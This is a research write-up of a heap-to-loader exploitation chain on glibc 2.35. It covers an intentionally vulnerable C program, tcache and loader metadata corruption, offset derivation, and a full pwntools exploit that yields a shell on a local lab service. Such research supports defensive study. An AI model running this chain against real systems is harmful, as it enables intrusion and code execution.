![heap-to-loader](https://lowlevel.re/uploads/1769708079156.png)

## Abstract

Modern heap hardening mechanisms — including **tcache**, allocator-level **size restrictions**, and **Full RELRO** — are commonly assumed to drastically reduce the exploitability of heap-based vulnerabilities, particularly in the absence of memory disclosure primitives.

This paper demonstrates that this assumption is **fundamentally incomplete**.

We present a fully detailed, end-to-end exploitation chain that derives a **precise, byte-wise relative write primitive** from a constrained heap vulnerability, bypasses allocator-enforced size limits, **corrupts tcache metadata itself**, and escalates into **dynamic loader metadata corruption**, resulting in **arbitrary code execution under Full RELRO**, **without GOT**, **without PLT**, and **without absolute address disclosure**.

Rather than relying on a single powerful bug, this work focuses on the **composition of weak primitives across subsystems**: heap metadata corruption, tcache trust violations, pointer confusion, and dynamic loader metadata abuse. The result is not a fragile exploit, but a **general exploitation methodology** applicable to modern post-mitigation environments.

---

## Scope & Assumptions

This exploitation chain is demonstrated against a specific glibc allocator and dynamic loader configuration. Certain properties — such as relative DSO layout and the presence of writable loader mappings — are **empirical rather than ABI-guaranteed**.

The objective is not universal exploit reliability across all systems, but to demonstrate that **modern hardening does not eliminate cross-subsystem composition attacks** when implicit trust boundaries remain intact.

---

## 1. Threat Model

The attacker has:

* A **heap-based out-of-bounds write**

    * byte-granular
    * relative to a valid allocation, at a **signed** offset (reaches both directions)
* A **signed index confusion** allowing unintended `free()` targets
* **No arbitrary memory read**
* **No absolute address disclosure**
* All standard modern mitigations enabled (ASLR, NX, PIE, Full RELRO)

The attacker cannot:

* leak libc or heap base addresses directly
* overwrite function pointers directly
* invoke PLT- or GOT-based resolution paths

This threat model reflects realistic post-mitigation exploitation scenarios and explicitly forbids classic shortcuts commonly relied upon in historical heap exploits.

### Environment

* glibc **2.35-0ubuntu3.5** (Ubuntu 22.04, `jammy-20231211.1`, 11 Dec 2023)
* ld-linux-x86-64.so.2, same build
* GCC 11.4.0
* x86_64, Full RELRO, PIE, NX, ASLR enabled

`ubuntu:22.04` is a floating tag: Ubuntu re-publishes it on every `jammy-security`
update, and its glibc patch level drifts over time (observed: 3.1 in Nov 2023,
up to 3.19 by Dec 2026). Same minor version (2.35), but internal addresses
(one_gadget candidates, loader-internal offsets) shift between patch levels —
a PoC hardcoding absolute offsets silently breaks when the base image is
rebuilt months later, with no code change on the exploit side.

Both Dockerfiles therefore pin the base image by **digest**, not tag:

```
FROM ubuntu:22.04@sha256:bbf3d1baa208b7649d1d0264ef7d522e1dc0deeeaaf6085bf8e4618867f03494
```

which resolves to `jammy-20231211.1` = glibc 2.35-0ubuntu3.5. One additional
gotcha: `Build/Dockerfile.build` runs `apt-get install libc6-dev`, which
refreshes the package index against the *current* archive and silently
upgrades glibc inside the build container — so copying `libc.so.6` from that
container reintroduces drift even with the base image pinned. `build_image.sh`
instead extracts `libc.so.6` / `ld-linux-x86-64.so.2` directly from the pinned
**base** image (a throwaway `docker create` on it, before any `apt-get` runs),
guaranteeing the exact 3.5 build regardless of what the build stage installs.

---

## 2. High-Level Invariant

> **Invariant — Cross-Subsystem Trust Invariant**
> If attacker-controlled data is interpreted as trusted allocator or loader metadata, control-flow integrity is lost.

This invariant recurs across subsystems that are typically analyzed in isolation:

* Heap chunk metadata (`size` field semantics)
* Tcache freelist management and saturation logic
* Dynamic loader metadata (`DT_SYMTAB`, `Elf64_Sym` resolution)

This exploit demonstrates that **violating allocator invariants enables violating loader invariants**, even though these components belong to distinct layers of the runtime.

---

## 3. Exploitation Overview

```
heap OOB write
   ↓
forged chunk sizes
   ↓
tcache saturation
   ↓
unsorted bin transition
   ↓
arena overlap
   ↓
libc-relative write
   ↓
loader metadata corruption
   ↓
ELF symbol forgery
   ↓
RIP control
```

Each step preserves allocator and loader *structural validity* while progressively expanding attacker influence across trust boundaries.

---

## 4. Vulnerable Program

The following program intentionally models two weak but realistic bugs: a byte-wise relative heap write at an attacker-controlled **signed** offset (the `off` in `edit()` is an unbounded `int`, so it reaches both forward and backward) and a signed index confusion during `free()`.

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define MAX 8
#define MAX_SZ 0x90

void *heapbase;
char *table[MAX];

void getheap(void){
    void *a = malloc(0x500);
    free(a);
    heapbase = (void *)((char *)a - 0x290);
}

void create(void) {
    int idx, size;
    scanf("%d", &idx);
    scanf("%d", &size);

    if (idx >= MAX || size <= 0 || size > MAX_SZ)
        return;

    getchar();

    table[idx] = malloc(size);
    fgets(table[idx], size, stdin);
}

void edit(void) {
    int idx;
    int off;
    unsigned char val;

    scanf("%d", &idx);
    if (idx >= MAX) return;

    scanf("%d", &off);
    scanf("%hhx", &val);
    table[idx][off] = val;
}

void destroy(void) {
    int idx;

    scanf("%d", &idx);
    if (idx >= MAX)
        return;

    free(table[idx]);
    table[idx] = NULL;
}

int main(void) {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
    getheap();

    while (1) {
        int c;
        scanf("%d", &c);

        if (c == 1) create();
        if (c == 2) edit();
        if (c == 3) destroy();
        if (c == 4) _exit(0);
    }
}
```

---

## 5. Primitive #1 — Byte-wise Relative Heap Write

The `edit()` function permits a single-byte write at an attacker-controlled **signed** offset from a valid heap allocation.

Properties:

* byte-level precision
* relative addressing
* signed offset — reaches both forward and backward (the exploit uses both: forward to reach loader metadata, backward to reach the `stdin` `FILE` that sits *before* the libc anchor)
* no direct control-flow overwrite

In isolation, this primitive is insufficient to hijack execution. Its power emerges only through **systematic invariant violation**.

---

## 6. Forging Heap Chunk Sizes

Eight chunks of size `0x30` are allocated contiguously. Using the relative OOB primitive, adjacent chunk size fields are modified.

Encoding a size value of `0x291` yields:

* a usable chunk size of `0x290`
* correct alignment
* `prev_inuse = 1`

glibc does **not validate the provenance** of size fields during `free()`, only their internal consistency.

![fake-sizes](https://lowlevel.re/uploads/1769764729102.png)

---

## 7. Tcache Saturation and Semantic Pivot

Seven forged frees saturate `tcache[0x290]`. Once saturated:

* further frees bypass tcache
* the allocator transitions to unsorted bin handling
* allocation-time size restrictions are no longer relevant

This represents a **semantic pivot**: allocator behavior changes without violating allocator invariants.

![tcache-full](https://lowlevel.re/uploads/1769764980711.png)

---

## 8. Primitive #2 — Signed Index Confusion

The `destroy()` function checks `idx >= MAX` but does not reject negative values. The `table` array is located in the BSS section, and at negative offsets lies the `heapbase` pointer — initialized during `getheap()` to point to the base of the heap arena.

When `destroy(-4)` is called, the program computes `table[-4]`, which reads the `heapbase` pointer and passes it to `free()`. This effectively frees the **tcache\_perthread\_struct** located at the beginning of the heap, since glibc places this metadata structure at the base of the initial heap mapping.

glibc accepts this pointer as a valid chunk address without validating its provenance, modeling a common class of real-world sign and bounds bugs.

---

## 9. Freeing Tcache Metadata Itself

With tcache saturated (7 entries in tcache\[0x290\]), the `free()` of `heapbase` causes **tcache\_perthread\_struct itself** to be interpreted as an unsorted bin chunk.

> Allocator bookkeeping data becomes attacker-controlled heap data.

![unsorted-tcache](https://lowlevel.re/uploads/1769764737682.png)

---

## 10. Deriving a libc-Relative Write Primitive

Subsequent allocations return memory backed by libc arena structures. Combined with the original byte-wise OOB write, this yields a **precise, byte-granular, signed relative write primitive anchored in libc memory**.

![libc-in-heap](https://lowlevel.re/uploads/1769764735179.png)

At this stage, the attacker gains influence over libc state without any address disclosure.

---

## 11. Transition to Loader Metadata

From the libc anchor, writable loader mappings are reachable via relative offsets. Targeted structures include:

* `DT_SYMTAB` pointers inside `struct link_map`
* concrete `Elf64_Sym` entries of already-loaded DSOs

This transition exploits **runtime loader resolution semantics**, described in detail in the companion work *ret2dso*. Like ret2dso, this stage rides **libc's own lazy resolution path**, so it no longer fires once libc itself is built `BIND_NOW` (glibc ~2.38–2.39+ on mainstream distros; check with `readelf -d libc.so.6 | grep -i now`). The heap chain up to the libc-relative write primitive is unaffected.

---

## 12. ELF Symbol Forgery

During runtime resolution, the loader computes:

```
resolved = sym->st_value + l_addr
```

Only `st_value` influences control flow. All other fields may be reused from an existing legitimate symbol entry, preserving structural consistency.

---

## 13. Runtime Resolution Trigger

A single-byte corruption inside the `stdin` `FILE` structure redirects execution into a libc path that performs runtime symbol resolution.

Because loader metadata has already been corrupted, this resolution yields **direct control of RIP under Full RELRO**.

---

## 14. Address Discovery Strategy

Relative drift between libc and `ld.so` is **empirical rather than guaranteed**, but sufficiently constrained in practice to permit retry-based exploitation.

Importantly, this technique relies on **reachability rather than predictability**: no fixed offsets or brute force of address space are required.

### 14.1 Deriving `ONE_GADGET_OFFSET`

The forged `st_value` is computed as `-(LD_LIBC_DRIFT + ONE_GADGET_OFFSET)`, so
that `resolved = l_addr(ld) + st_value`. Algebraically this reduces to
`resolved = stdin_addr - ONE_GADGET_OFFSET` (independent of `LD_LIBC_DRIFT`),
so the correct constant is:

```
ONE_GADGET_OFFSET = offset(_IO_2_1_stdin_ in libc) - offset(chosen one_gadget)
```

For the pinned libc (`readelf -sW libc.so.6 | grep _IO_2_1_stdin_` → `0x219aa0`)
and `one_gadget libc.so.6`, the gadget `0xebc88` —
`execve("/bin/sh", rsi, rdx)` — gives:

```
ONE_GADGET_OFFSET = 0x219aa0 - 0xebc88 = 0x12de18
```

This was confirmed empirically against the live jail (8/8 successful shells),
not derived from theory alone — several nearby gadgets satisfy the formula
numerically but fail their `one_gadget` constraints at runtime (e.g. `rdx`
not pointing at a valid envp), so each candidate was tried against the
running service rather than assumed correct from the offset arithmetic.

### 14.2 Deriving `LD_LIBC_DRIFT` (no-leak primitive)

This binary exposes **no read primitive** at all (`create`/`edit`/`destroy`
only write), so `LD_LIBC_DRIFT` (`ld_base - stdin_addr`) cannot be leaked at
runtime — it must be a constant, measured once offline, that holds for every
connection. This only works because **nsjail disables ASLR's inter-library
spacing** for this jail: the absolute base of each run is still randomized,
but the *relative* distance between `ld.so` and `libc` stays fixed.

This is *not* true on an unconstrained host — sampling the same binary locally
(outside the jail, under default ASLR) gave drift values ranging from
`0x37000` to `0x211000` across ten runs, i.e. essentially unusable. The
constant only holds **inside the jail's own sandboxing**, so it must be
measured there, not on a dev machine:

```sh
docker exec <jail_container> sh -c '
  cd /srv/app; ./run & pid=$!; sleep 0.2
  grep -m1 "/srv/app/libc.so.6"              /proc/$pid/maps | cut -d- -f1
  grep -m1 "/srv/app/ld-linux-x86-64.so.2"   /proc/$pid/maps | cut -d- -f1
'
```

Repeated across several launches, `ld_base - libc_base` was constant at
`0x232000`. Subtracting the stdin offset inside libc:

```
LD_LIBC_DRIFT = 0x232000 - 0x219aa0 = 0x18560
```

(the previously committed `0x1a8560` was simply a typo — one extra digit —
never caught because the exploit had not been re-run since it was written).

---

## 15. Full Exploit

The following exploit implements the complete chain described above. It is intentionally verbose and structured to mirror the conceptual phases, making the correspondence between theory and practice explicit. It targets the deployed jail directly (`remote`), wrapped in a retry loop — consistent with §14's point that the drift is *empirical, not guaranteed*: it happens to hold reliably against this jail (nsjail disables inter-library ASLR here, see §14.2), but nothing in the technique promises that elsewhere, so the exploit does not assume a single attempt will succeed.

```python
from pwn import *

context.binary = elf = ELF("dist/heap-to-loader", checksec=False)
context.log_level = "info"

# -------------------------------------------------
# Heap interaction primitives
# -------------------------------------------------
def heap_alloc(io, slot, size, data=b"A"):
    io.sendline(b"1")
    io.sendline(str(slot).encode())
    io.sendline(str(size).encode())
    io.sendline(data)

def heap_byte_write(io, slot, offset, byte_hex):
    io.sendline(b"2")
    io.sendline(str(slot).encode())
    io.sendline(str(offset).encode())
    io.sendline(byte_hex)

def heap_free(io, slot):
    io.sendline(b"3")
    io.sendline(str(slot).encode())

# -------------------------------------------------
# Derived libc-relative write primitive
# -------------------------------------------------
def libc_relative_write(io, anchor_slot, relative_offset, payload: bytes):
    for i, b in enumerate(payload):
        heap_byte_write(io, anchor_slot, relative_offset + i, f"{b:02x}".encode())


# glibc 2.35-0ubuntu3.5 (ubuntu:22.04@sha256:bbf3d1b... = jammy-20231211.1)
ONE_GADGET_OFFSET = 0x12de18  # execve("/bin/sh", rsi, rdx) @ 0xebc88 — see README §14.1
LD_LIBC_DRIFT     = 0x18560   # ld_base - stdin_addr, measured via /proc/<pid>/maps inside
                               # THIS jail (nsjail disables inter-library ASLR here — see
                               # README §14.2). Not guaranteed on a different jail/runtime,
                               # hence the retry loop below rather than a single attempt.

found = False
attempt = 1

while not found:
    io = None
    try:
        log.info(f"Attempt: {attempt}")
        io = remote("localhost", 1447)

        # -------------------------------------------------
        # Phase 1 — Heap grooming and chunk size forgery
        # -------------------------------------------------
        for i in range(8):
            heap_alloc(io, i, 0x30)

        # Forge adjacent chunk size fields to 0x291
        for i in range(7):
            heap_byte_write(io, 0, (i * 0x40) + 0x38, b"91")
            heap_byte_write(io, 0, (i * 0x40) + 0x39, b"02")

        # -------------------------------------------------
        # Phase 2 — Tcache saturation
        # -------------------------------------------------
        for i in range(8):
            heap_free(io, i)

        # -------------------------------------------------
        # Phase 3 — Free heap base
        # -------------------------------------------------
        heap_free(io, -4)

        # Force unsorted bin allocation
        heap_alloc(io, 0, 0x80, p16(1) * 4)

        # Allocation backed by libc arena structures
        heap_alloc(io, 1, 0x30)

        # -------------------------------------------------
        # Phase 4 — Transition to loader metadata (ret2dso)
        # -------------------------------------------------
        ARENA_TO_STDIN_OFFSET     = -0x240
        STDIN_VTABLE_OFFSET       = 0xd8
        LINKMAP_SYMTAB_OFFSET     = 0xb60
        DSO_SYMBOL_OFFSET         = 0x208
        LD_WRITABLE_BASE_OFFSET   = 0x3a000

        forged_st_value = (
            -(LD_LIBC_DRIFT + ONE_GADGET_OFFSET)
            & 0xffffffffffffffff
        )

        forged_symbol = (
            p64(0x19) +                     # st_name (copied)
            p64(0xd001200000020) +          # metadata fields
            p64(forged_st_value)            # forged st_value
        )

        # Redirect DT_SYMTAB inside loader metadata
        target = (
            ARENA_TO_STDIN_OFFSET
            + LD_LIBC_DRIFT
            + LD_WRITABLE_BASE_OFFSET
            + LINKMAP_SYMTAB_OFFSET
        )
        libc_relative_write(io, 1, target, b"\xf0")

        # Overwrite a concrete Elf64_Sym entry
        target = (
            ARENA_TO_STDIN_OFFSET
            + LD_LIBC_DRIFT
            + LD_WRITABLE_BASE_OFFSET
            + DSO_SYMBOL_OFFSET
        )
        libc_relative_write(io, 1, target, forged_symbol)

        # -------------------------------------------------
        # Phase 5 — Trigger runtime resolution via FILE corruption
        # -------------------------------------------------
        target = ARENA_TO_STDIN_OFFSET + STDIN_VTABLE_OFFSET + 7
        libc_relative_write(io, 1, target, b"\xff")

        io.sendline(b"id")
        if b"uid" in io.clean(timeout=2):
            found = True
            io.interactive()

    except Exception:
        pass
    finally:
        if io is not None and not found:
            io.close()
        attempt += 1
```

---

## 16. Conclusion

Modern mitigations increasingly harden individual subsystems in isolation. This work demonstrates that exploitation remains viable where **implicit trust assumptions cross subsystem boundaries**.

As long as allocator, libc, and loader metadata remain mutually trusted, **weak primitives can be systematically composed into full control-flow compromise**, even under Full RELRO and without memory disclosure.

Source code & environment setup: https://github.com/retleave/pocs

---

*This document is intended for defensive research and educational purposes.*